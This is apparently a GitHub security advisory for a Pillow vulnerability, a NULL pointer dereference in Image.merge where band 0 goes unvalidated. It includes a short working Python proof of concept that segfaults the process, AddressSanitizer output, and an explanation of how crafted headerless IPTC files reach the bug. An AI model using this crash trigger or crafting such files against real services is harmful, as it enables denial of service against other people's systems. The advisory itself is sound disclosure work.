---
id: "ghsa-cp9v-662q-vvx9"
title: "GHSA-cp9v-662q-vvx9: Pillow: NULL pointer dereference in Image.merge via an unvalidated band 0"
aliases:
  - "GHSA-cp9v-662q-vvx9"
  - "CVE-2026-112405"
order: 79738978
ghsa:
  id: "GHSA-cp9v-662q-vvx9"
  severity: "HIGH"
  published: "2026-10-21T20:30:25Z"
  modified: "2026-10-21T20:30:25Z"
  ecosystems:
    - "PyPI"
  packages:
    - "pillow"
  cwes:
    - "CWE-476"
---

# GHSA-cp9v-662q-vvx9: Pillow: NULL pointer dereference in Image.merge via an unvalidated band 0

| Field | Value |
| --- | --- |
| Advisory | GHSA-cp9v-662q-vvx9 |
| Aliases | CVE-2026-112405 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-476](https://cwe.mitre.org/data/definitions/476.html) |
| Published | 2026-10-21T20:30:25Z |
| Modified | 2026-10-21T20:30:25Z |
| Reviewed by GitHub | 2026-10-21T20:30:25Z |
| Published by NVD | 2026-10-19T22:17:08Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | pillow | introduced 12.0.0, fixed 13.0.0 |  |

## Details

##### Summary
`Image.merge()` checks the mode of every input band except band 0. If band 0 is a single-band `I` or `F` image, the native merge routine reads a pixel pointer that is NULL for those modes and the process crashes. The IPTC plugin reaches this from a plain `Image.open()` followed by a load, and IPTC has no magic-byte prefilter, so a crafted file with no recognizable header can drive it.

##### Details
The validation loop skips band 0:

- `src/PIL/Image.py:3795` iterates `for band in bands[1:]` and checks mode and size only for those.

For an `I` or `F` image the 8-bit plane `image8` is NULL (only `image32` is set). `ImagingMerge` dereferences `bands[0]->image8[y]` for the multi-band output modes:

- `src/libImaging/Bands.c:302`, `:311`, `:321`

The IPTC loader builds the band list from an attacker-typed sub-image and passes it to merge with the sub-image at index 0:

- `src/PIL/IptcImagePlugin.py:156-160`
- `src/PIL/IptcImagePlugin.py:169` registers the opener with no accept function.

##### PoC
```python
from PIL import Image

# Band 0 is a single-band "I" image: its image8 plane is NULL. merge() validates only
# bands[1:], so the native ImagingMerge dereferences the NULL plane for band 0.
band0 = Image.new("I", (4, 4))
Image.merge("RGB", [band0, Image.new("L", (4, 4)), Image.new("L", (4, 4))])
```

Run it:
```
$ python 02_poc.py
Segmentation fault (core dumped)
```

Observed on a source build of commit `3e2ab96`.

Under AddressSanitizer:
```
==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000
    #0 ImagingMerge   src/libImaging/Bands.c:311
    #1 _merge         src/_imaging.c:2492
SUMMARY: AddressSanitizer: SEGV src/libImaging/Bands.c:311 in ImagingMerge
```
The null address confirms the dereference of the missing `image8` plane for band 0.

##### Impact
NULL pointer dereference in a C extension. A crafted file opened and loaded through the IPTC path crashes the worker process. This is a hard crash, not a Python exception an application can catch.

## References

- WEB: <https://github.com/python-pillow/Pillow/security/advisories/GHSA-cp9v-662q-vvx9>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-112405>
- WEB: <https://github.com/python-pillow/Pillow/commit/b6ee66e8b2c2c0932bdf65f963268d9f2927ef86>
- PACKAGE: <https://github.com/python-pillow/Pillow>
- WEB: <https://github.com/python-pillow/Pillow/releases/tag/13.0.0>
